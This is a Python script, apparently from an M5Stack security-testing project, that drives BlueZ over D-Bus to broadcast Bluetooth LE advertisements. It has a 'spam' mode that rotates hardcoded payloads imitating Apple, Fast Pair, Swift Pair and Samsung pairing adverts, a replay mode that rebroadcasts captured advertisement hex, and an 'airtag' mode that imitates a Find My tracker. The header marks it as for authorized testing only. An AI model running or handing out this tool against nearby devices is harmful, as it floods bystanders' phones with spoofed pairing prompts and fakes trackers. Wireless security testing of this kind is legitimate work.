#!/usr/bin/env python3
# SPDX-FileCopyrightText: 2026 M5Stack Technology CO LTD
#
# SPDX-License-Identifier: MIT
"""BLE active advertising helper using BlueZ D-Bus LEAdvertisingManager1.

Modes: beacon, spam (rotating Apple/Fast Pair/Swift Pair/Samsung payloads),
spoof/replay (raw AD hex from a captured scan), replay.
Authorized testing only; stops and unregisters cleanly on SIGTERM/SIGINT.
"""
import argparse
import signal
import sys
import time

import dbus
import dbus.service
from dbus.mainloop.glib import DBusGMainLoop
from gi.repository import GLib

DBusGMainLoop(set_as_default=True)

BASE_SUFFIX = "-0000-1000-8000-00805f9b34fb"


class Advertisement(dbus.service.Object):
    def __init__(self, bus, path, properties):
        self.path = path
        self.properties = properties
        super().__init__(bus, path)

    @dbus.service.method("org.freedesktop.DBus.Properties", in_signature="ss", out_signature="v")
    def Get(self, interface, prop):
        return self.properties.get(prop, dbus.String(""))

    @dbus.service.method("org.freedesktop.DBus.Properties", in_signature="s", out_signature="a{sv}")
    def GetAll(self, interface):
        return self.properties

    @dbus.service.method("org.bluez.LEAdvertisement1", in_signature="", out_signature="")
    def Release(self):
        return


def parse_ad(hex_text):
    raw = bytes.fromhex("".join(ch for ch in hex_text if ch not in " :,-"))
    props = {"Type": dbus.String("broadcast")}
    service_uuids = []
    manufacturer = {}
    service_data = {}
    idx = 0
    while idx < len(raw):
        length = raw[idx]
        idx += 1
        if length == 0 or idx + length > len(raw):
            break
        ad_type = raw[idx]
        payload = raw[idx + 1:idx + length]
        idx += length
        if ad_type in (0x02, 0x03):
            for i in range(0, len(payload) - 1, 2):
                short = payload[i] | (payload[i + 1] << 8)
                service_uuids.append(dbus.String(f"{short:08x}{BASE_SUFFIX}"))
        elif ad_type == 0x09 and payload:
            props["LocalName"] = dbus.String(payload.decode("utf-8", "replace"))
        elif ad_type == 0x0A and payload:
            props["TxPower"] = dbus.Int16(int.from_bytes(payload[:1], "little", signed=True))
        elif ad_type == 0x16 and len(payload) >= 2:
            short = payload[0] | (payload[1] << 8)
            uuid = dbus.String(f"{short:08x}{BASE_SUFFIX}")
            service_data[uuid] = dbus.Array([dbus.Byte(b) for b in payload[2:]], signature="y")
        elif ad_type == 0xFF and len(payload) >= 2:
            company = payload[0] | (payload[1] << 8)
            manufacturer[dbus.UInt16(company)] = dbus.Array([dbus.Byte(b) for b in payload[2:]], signature="y")
    if service_uuids:
        props["ServiceUUIDs"] = dbus.Array(service_uuids, signature="s")
    if manufacturer:
        props["ManufacturerData"] = dbus.Dictionary(manufacturer, signature="qv")
    if service_data:
        props["ServiceData"] = dbus.Dictionary(service_data, signature="sv")
    if "LocalName" not in props:
        props["LocalName"] = dbus.String("ThreatMatrix")
    return props


def payload_set():
    # AD structures for Apple status, Fast Pair, Microsoft Swift Pair, Samsung.
    return [
        "07ff4c0012020003",
        "0716fe2c2c123456",
        "06ff0600030301",
        "0bff7500614d277a8c4b723e21",
    ]


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--mode", choices=["beacon", "spam", "spoof", "replay", "airtag"], default="beacon")
    parser.add_argument("--hex", default="")
    parser.add_argument("--seconds", type=int, default=20)
    args = parser.parse_args()

    bus = dbus.SystemBus(private=True)
    manager = dbus.Interface(bus.get_object("org.bluez", "/"),
                             "org.freedesktop.DBus.ObjectManager")
    adapter_path = None
    for path, interfaces in manager.GetManagedObjects().items():
        if "org.bluez.Adapter1" in interfaces:
            adapter_path = path
            break
    if not adapter_path:
        print("ADV error: no BlueZ adapter", file=sys.stderr)
        return 1
    try:
        dbus.service.BusName("org.threatmatrix.adv", bus)
    except Exception:
        pass
    ad_manager = dbus.Interface(bus.get_object("org.bluez", adapter_path),
                                "org.bluez.LEAdvertisingManager1")
    # Bring the adapter up and enable LE/advertising (best effort).
    try:
        props = dbus.Interface(bus.get_object("org.bluez", adapter_path),
                               "org.freedesktop.DBus.Properties")
        props.Set("org.bluez.Adapter1", "Powered", dbus.Boolean(True))
    except Exception:
        pass

    stop = {"flag": False}
    def handle_signal(_signum, _frame):
        stop["flag"] = True
    signal.signal(signal.SIGTERM, handle_signal)
    signal.signal(signal.SIGINT, handle_signal)

    payloads = []
    if args.mode in ("spoof", "replay"):
        if not args.hex:
            print("ADV error: --hex required for spoof/replay", file=sys.stderr)
            return 2
        payloads = [args.hex]
    elif args.mode == "spam":
        payloads = payload_set()
    elif args.mode == "airtag":
        payloads = ["0bff4c001219001122334455"]
    else:
        payloads = ["0bff4c00010203040506", "0616aa fe10 00 01".replace(" ", "")]

    ctx = GLib.MainContext.default()

    def pump(done, timeout):
        deadline = time.time() + timeout
        while not done["flag"] and time.time() < deadline:
            while ctx.pending():
                ctx.iteration(False)
            time.sleep(0.02)

    def register(ad):
        done = {"flag": False, "error": None}
        def ok():
            done["flag"] = True
        def err(exc):
            done["flag"] = True
            done["error"] = str(exc)
        ad_manager.RegisterAdvertisement(ad.path, {}, reply_handler=ok, error_handler=err)
        pump(done, 6.0)
        if not done["flag"]:
            return "timeout waiting for BlueZ RegisterAdvertisement reply"
        return done["error"]

    def unregister(ad):
        done = {"flag": False, "error": None}
        def ok():
            done["flag"] = True
        def err(exc):
            done["flag"] = True
            done["error"] = str(exc)
        ad_manager.UnregisterAdvertisement(ad.path, reply_handler=ok, error_handler=err)
        pump(done, 3.0)

    ad = None
    start = time.time()
    index = 0
    try:
        while not stop["flag"] and (time.time() - start) < max(1, args.seconds):
            if ad is not None:
                unregister(ad)
                try:
                    ad.remove_from_connection()
                except Exception:
                    pass
            props = parse_ad(payloads[index % len(payloads)])
            index += 1
            ad = Advertisement(bus, f"/org/threatmatrix/advertisement{index}", props)
            error = register(ad)
            if error:
                print(f"ADV error: RegisterAdvertisement failed: {error}", file=sys.stderr)
                return 1
            print(f"ADV active mode={args.mode} payload={payloads[(index - 1) % len(payloads)]}", flush=True)
            hold_until = time.time() + (0.8 if args.mode == "spam" else min(1.0, max(0.1, args.seconds)))
            while time.time() < hold_until and not stop["flag"]:
                while ctx.pending():
                    ctx.iteration(False)
                time.sleep(0.05)
        print("ADV stopped", flush=True)
    finally:
        if ad is not None:
            unregister(ad)
    return 0


if __name__ == "__main__":
    sys.exit(main())
